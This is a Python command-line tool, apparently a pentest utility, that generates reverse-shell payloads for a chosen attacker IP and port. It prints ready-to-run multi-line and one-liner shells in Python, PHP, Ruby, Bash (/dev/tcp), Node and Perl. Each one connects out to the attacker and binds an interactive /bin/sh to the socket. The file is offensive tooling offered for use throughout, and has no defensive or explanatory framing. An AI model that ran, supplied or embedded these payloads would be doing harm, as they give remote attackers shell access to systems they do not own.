#!/usr/bin/env python3
import argparse
import sys

def generate_reverse_shell(language, ip, port, one_liner=False):
    shells = {
        "python": {
            "multi": f"""import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{ip}", {port}))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])""",
            "one_liner": f'python3 -c \'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}", {port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\''
        },
        "php": {
            "multi": f"""<?php
$ip = "{ip}";
$port = {port};
$socket = fsockopen($ip, $port);
$descriptorspec = array(
   0 => array("pipe", "r"),
   1 => array("pipe", "w"),
   2 => array("pipe", "w")
);
$process = proc_open("/bin/sh", $descriptorspec, $pipes, null, null);
if (is_resource($process)) {{
    fclose($pipes[0]);
    stream_set_blocking($pipes[1], 0);
    stream_set_blocking($pipes[2], 0);
    while (!feof($socket)) {{
        $read = array($socket, $pipes[1], $pipes[2]);
        $write = null;
        $except = null;
        if (stream_select($read, $write, $except, null) > 0) {{
            if (in_array($socket, $read)) {{
                $input = fread($socket, 1024);
                fwrite($pipes[0], $input);
            }}
            if (in_array($pipes[1], $read)) {{
                $output = fread($pipes[1], 1024);
                fwrite($socket, $output);
            }}
            if (in_array($pipes[2], $read)) {{
                $error = fread($pipes[2], 1024);
                fwrite($socket, $error);
            }}
        }}
    }}
    fclose($socket);
    proc_close($process);
}}
?>""",
            "one_liner": f'php -r \'$ip="{ip}";$port={port};$socket=fsockopen($ip,$port);$descriptorspec=array(0=>array("pipe","r"),1=>array("pipe","w"),2=>array("pipe","w"));$process=proc_open("/bin/sh",$descriptorspec,$pipes);if(is_resource($process)){{fclose($pipes[0]);stream_set_blocking($pipes[1],0);stream_set_blocking($pipes[2],0);while(!feof($socket)){{$read=array($socket,$pipes[1],$pipes[2]);$write=null;$except=null;if(stream_select($read,$write,$except,null)>0){{if(in_array($socket,$read)){{$input=fread($socket,1024);fwrite($pipes[0],$input);}}if(in_array($pipes[1],$read)){{$output=fread($pipes[1],1024);fwrite($socket,$output);}}if(in_array($pipes[2],$read)){{$error=fread($pipes[2],1024);fwrite($socket,$error);}}}}}}fclose($socket);proc_close($process);\''
        },
        "ruby": {
            "multi": f"""require 'socket'
s = TCPSocket.new("{ip}", {port})
while line = s.gets
    IO.popen(line.strip, "r") {{|f| IO.copy_stream(f, s)}}
end""",
            "one_liner": f'ruby -rsocket -e \'s=TCPSocket.new("{ip}",{port});while line=s.gets;IO.popen(line.strip,"r"){{|f|IO.copy_stream(f,s)}};end\''
        },
        "bash": {
            "multi": f"""bash -i >& /dev/tcp/{ip}/{port} 0>&1""",
            "one_liner": f'bash -c \'bash -i >& /dev/tcp/{ip}/{port} 0>&1\''
        },
        "node": {
            "multi": f"""const net = require('net');
const spawn = require('child_process').spawn;
const client = new net.Socket();
client.connect({port}, "{ip}", () => {{
    const sh = spawn('/bin/sh', []);
    client.pipe(sh.stdin);
    sh.stdout.pipe(client);
    sh.stderr.pipe(client);
}});""",
            "one_liner": f'node -e "const net=require(\'net\'),spawn=require(\'child_process\').spawn;client=new net.Socket();client.connect({port},\'{ip}\',()=>{{sh=spawn(\'/bin/sh\');client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);}});"'
        },
        "perl": {
            "multi": f"""use Socket;
socket(S, PF_INET, SOCK_STREAM, getprotobyname('tcp'));
if(connect(S, sockaddr_in({port}, inet_aton("{ip}")))) {{
    open(STDIN, ">&S");
    open(STDOUT, ">&S");
    open(STDERR, ">&S");
    exec("/bin/sh -i");
}}""",
            "one_liner": f'perl -e \'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}};\''
        }
    }

    if language not in shells:
        print(f"[!] Unsupported language: {language}", file=sys.stderr)
        sys.exit(1)

    shell = shells[language]["one_liner"] if one_liner else shells[language]["multi"]
    print(f"\n=== {language.upper()} {'(One-Liner)' if one_liner else '(Multi-Line)'} ===")
    print(shell)

def main():
    parser = argparse.ArgumentParser(
        description="Reverse Shell Generator (RevGen)",
        formatter_class=argparse.RawTextHelpFormatter
    )
    parser.add_argument("--ip", required=True, help="Attacker IP")
    parser.add_argument("--port", required=True, type=int, help="Attacker Port")
    parser.add_argument(
        "--language",
        choices=["python", "php", "ruby", "bash", "node", "perl"],
        required=True,
        help="Target language"
    )
    parser.add_argument(
        "--one-liner",
        action="store_true",
        help="Generate one-liner shell"
    )

    args = parser.parse_args()
    generate_reverse_shell(args.language, args.ip, args.port, args.one_liner)

if __name__ == "__main__":
    main()

